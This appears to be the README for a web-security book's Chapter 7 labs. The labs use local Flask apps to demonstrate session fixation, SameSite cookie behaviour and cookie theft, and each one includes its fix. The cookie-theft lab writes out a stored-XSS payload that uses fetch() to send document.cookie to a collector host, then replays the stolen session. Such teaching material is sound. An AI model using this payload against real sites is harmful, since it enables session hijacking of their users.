# Chapter 7: Sessions and Their Defences

Book sections: **fixating a session**, **stealing a session cookie** and **isolating SameSite**

All three labs use Flask in the shared virtual environment, with no containers. Run `./setup.sh` once from the repository root.

**Before each browser lab, delete cookies and site data for `127.0.0.1` and `localhost`.** Browsers share cookies between ports, so leftovers from other labs change the results. When you finish, remove the lab cookies again.

## `session-fixation-lab/`: two terminals

```bash
# Terminal 1
cd ch07-sessions-and-their-defences/session-fixation-lab
./run.sh                 # vulnerable

# Terminal 2
cd ch07-sessions-and-their-defences/session-fixation-lab
./attack.sh              # 4a-4e: attacker ends up logged in as alice, having stolen nothing
```

Then in Terminal 1 press Ctrl+C, run `./run.sh fixed`, and run `./attack.sh` again in Terminal 2. This time the last line prints `Please log in at /login?user=alice`.

## `cookie-theft-lab/`: three terminals plus your browser

```bash
# Terminal 1: the attacker's collector
cd ch07-sessions-and-their-defences/cookie-theft-lab
./run-collector.sh

# Terminal 2: the app
cd ch07-sessions-and-their-defences/cookie-theft-lab
./run-app.sh

# Terminal 3: used once, for the cookie reuse
```

1. As the attacker, open `http://127.0.0.1:5004/guestbook` and sign with this payload:
   `<img src=x onerror="fetch('http://127.0.0.1:8000/steal?c='+document.cookie)">`
2. As the victim, open `http://127.0.0.1:5004/login`. Terminal 1 prints `GET /steal?c=session_id=...`.
3. In Terminal 3, replay the value you saw: `./reuse-cookie.sh <value>`. It prints `Welcome, alice!`.
4. **Fix:** in Terminal 2 press Ctrl+C and run `./run-app.sh fixed` (this wipes the guestbook). Delete the `127.0.0.1` cookies in your browser, sign the payload again, log in again. The newest collector line now has an empty value: `GET /steal?c= HTTP/1.1`.

`HttpOnly` is damage limitation, not a fix. The stored-XSS hole is still open.

## `samesite-lab/`: why a test can mislead you

Use Chrome or Edge for the results in the book. Firefox also works, but the unspecified-`SameSite` cookie behaves differently (see the book).

```bash
# Terminal 1
cd ch07-sessions-and-their-defences/samesite-lab
./run-bank.sh            # port 5010; sets three cookies

# Terminal 2
cd ch07-sessions-and-their-defences/samesite-lab
./run-evil.sh            # port 5011
```

1. Open `http://127.0.0.1:5010/` to get the cookies.
2. **First run, confusing result:** open `http://127.0.0.1:5011/`. All three cookies are present, even `session_strict`. Two ports on one IP address are two origins but the *same site*, so nothing was cross-site.
3. **Corrected run:** open `http://localhost:5011/` instead (a different host name is a different site). The forged POST arrives with `null` for the cookies you set `Lax`/`Strict`; then open `http://localhost:5011/link` and click the link to see the GET results from the book's table.
4. **Prove the CSRF token check is real (step 6).** Stop both apps with Ctrl+C. Then:

```bash
# Terminal 1
./run-ch6-bank-fixed.sh       # runs the Chapter 6 bank with FIXED=1 on port 5001

# Terminal 3
./token-check.sh              # prints 403
```
